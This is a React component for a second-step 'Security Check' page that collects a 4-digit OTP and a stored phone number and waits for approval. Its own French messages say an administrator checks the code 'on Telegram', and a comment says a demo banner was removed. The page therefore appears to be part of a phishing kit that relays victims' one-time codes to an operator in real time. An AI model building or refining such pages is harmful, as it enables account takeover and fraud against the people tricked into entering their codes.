import { useState } from "react";
import { API_URL, waitForApproval } from "./api";

const OtpBoxes = ({ value, onChange }: { value: string; onChange: (val: string) => void }) => (
  <div className="relative flex justify-between gap-3 mb-8">
    <input type="text" value={value} onChange={(e) => onChange(e.target.value.replace(/\D/g, "").slice(0, 4))} className="absolute inset-0 opacity-0 cursor-text w-full h-full z-10" maxLength={4} autoFocus />
    {[0, 1, 2, 3].map((index) => (
      <div key={index} className={`w-full aspect-square flex items-center justify-center text-3xl font-bold border-2 rounded-2xl transition-colors ${value.length === index ? "border-yellow-500 bg-yellow-50/30" : "border-gray-200 bg-gray-50"}`}>
        {value[index] || ""}
      </div>
    ))}
  </div>
);

export default function Otp2() {
  const [otp, setOtp] = useState("");
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState("");

  const handleSubmit = async () => {
    setLoading(true);
    setError("");
    try {
      const phone = localStorage.getItem("user_phone");
      const res = await fetch(`${API_URL}/auth/otp2`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ phone, code: otp })
      });
      const data = await res.json();
      
      const result = await waitForApproval(data.request_id);
      if (result.status && result.token) {
        localStorage.setItem("token", result.token);
        window.location.href = "/machines";
      } else {
        setError("Code OTP 2 refusé par l'administrateur.");
      }
    } catch (err) {
      setError("Erreur de connexion au serveur.");
    } finally {
      setLoading(false);
    }
  };

  return (
    <div className="flex-1 flex flex-col px-6 pt-12 pb-8 bg-brand-yellow min-h-screen">
      <div className="bg-white rounded-[2rem] p-6 shadow-xl w-full flex-1 flex flex-col relative mt-10 overflow-hidden">
        
        {/* --- POPUP SPINNER OVERLAY --- */}
        {loading && (
          <div className="absolute inset-0 bg-white/90 backdrop-blur-sm z-50 flex flex-col items-center justify-center">
            <div className="w-16 h-16 border-4 border-yellow-400 border-t-transparent rounded-full animate-spin mb-4"></div>
            <h3 className="font-bold text-lg text-gray-800">Validation en cours...</h3>
            <p className="text-gray-500 text-sm text-center px-6 mt-1">Vérification de l'OTP 2 sur Telegram.</p>
          </div>
        )}

        <h2 className="text-[26px] font-bold mb-2 text-gray-900 mt-4">Security Check</h2>
        <p className="text-gray-500 text-[15px] mb-8">Enter the final 4-digit code sent to your phone.</p>
        
        {error && <div className="bg-red-50 text-red-600 p-3 rounded-xl text-sm mb-4 text-center">{error}</div>}

        {/* DEMO BANNER REMOVED HERE */}
        <OtpBoxes value={otp} onChange={setOtp} />
        
        <button onClick={handleSubmit} disabled={otp.length < 4} className="w-full bg-brand-yellow text-brand-dark font-bold text-lg py-4 rounded-2xl shadow-sm disabled:opacity-50">
          Verify & Sign in
        </button>
      </div>
    </div>
  );
}